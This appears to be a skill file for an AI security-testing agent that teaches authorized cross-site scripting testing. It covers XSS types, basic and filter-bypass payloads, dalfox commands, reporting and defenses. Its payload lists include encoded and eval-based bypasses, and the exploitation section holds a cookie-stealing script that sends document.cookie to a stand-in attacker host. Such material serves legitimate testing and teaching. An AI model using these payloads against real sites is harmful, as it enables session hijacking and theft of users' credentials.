---
name: xss
description: "Invoke this skill when the task is authorized testing of cross-site scripting (XSS): reflected, stored and DOM-based XSS, payloads and filter bypasses, dalfox and Burp usage, verification, exploitation scenarios, reporting, and defenses."
---

<!-- Ported from AntiFox (AGPL-3.0), skills/xss-testing -->

# XSS Testing Skill

## Overview

Cross-site scripting (XSS) allows an attacker to execute malicious JavaScript in the victim's browser. This skill covers testing methods for reflected, stored, and DOM-based XSS.

## XSS Types

### 1. Reflected XSS
- The malicious script is passed through URL parameters
- The server returns a response that directly contains the script
- Requires the user to click a malicious link

### 2. Stored XSS
- The malicious script is stored on the server (database, files, etc.)
- Every user who visits the affected page executes the script
- Wider scope of impact

### 3. DOM-based XSS
- Client-side JavaScript handles user input improperly
- No server-side processing involved
- Triggered by modifying the DOM structure

## Testing Methodology

### Basic Payloads
```javascript
<script>alert('XSS')</script>
<img src=x onerror=alert('XSS')>
<svg onload=alert('XSS')>
<body onload=alert('XSS')>
```

### Filter Bypass

#### Case bypass
```javascript
<ScRiPt>alert('XSS')</ScRiPt>
```

#### Encoding bypass
```javascript
%3Cscript%3Ealert('XSS')%3C/script%3E
&#60;script&#62;alert('XSS')&#60;/script&#62;
```

#### Event handlers
```javascript
<img src=x onerror=alert(String.fromCharCode(88,83,83))>
<div onmouseover=alert('XSS')>hover</div>
<input onfocus=alert('XSS') autofocus>
```

#### Pseudo-protocols
```javascript
<a href="javascript:alert('XSS')">click</a>
<iframe src="javascript:alert('XSS')">
```

### Advanced Bypass Techniques

#### Using String.fromCharCode
```javascript
<script>alert(String.fromCharCode(88,83,83))</script>
```

#### Using eval and atob
```javascript
<script>eval(atob('YWxlcnQoJ1hTUycp'))</script>
```

#### Using HTML entities
```javascript
&#60;script&#62;alert('XSS')&#60;/script&#62;
```

## Tool Usage

### dalfox
```bash
# Basic scan
dalfox url "http://target.com/page?q=test"

# Specify parameter
dalfox url "http://target.com/page" -d "q=test" -X POST

# Use custom payloads
dalfox url "http://target.com/page?q=test" --custom-payload payloads.txt
```

### Burp Suite
- Use the Intruder module for bulk testing
- Use Repeater for manual testing
- Use Scanner for automatic detection

### Browser Console
- Test DOM-based XSS
- Inspect the JavaScript execution environment
- Debug payloads

## Verification and Exploitation

### Verification Steps
1. Confirm that the payload is executed
2. Check whether it is filtered or encoded
3. Test different contexts (HTML, JavaScript, attributes, etc.)
4. Assess the impact (cookie theft, session hijacking, etc.)

### Exploitation Scenarios
- Cookie theft: `<script>document.location='http://attacker.com/steal?cookie='+document.cookie</script>`
- Keylogging: inject keyboard event listeners
- Phishing: forge a login form
- Session hijacking: obtain the user's session token

## Reporting Points

- XSS type (reflected/stored/DOM)
- Trigger location and parameter
- Complete PoC
- Impact assessment
- Remediation advice (output encoding, CSP policy, etc.)
- After confirmation, record the finding with the `report_finding` tool (the platform's only entry point for findings): location, type, severity, reproduction steps/PoC, and remediation.

## Defenses

- Input validation and filtering
- Output encoding (HTML, JavaScript, URL)
- Content Security Policy (CSP)
- HttpOnly cookie flag
- Use secure frameworks and libraries
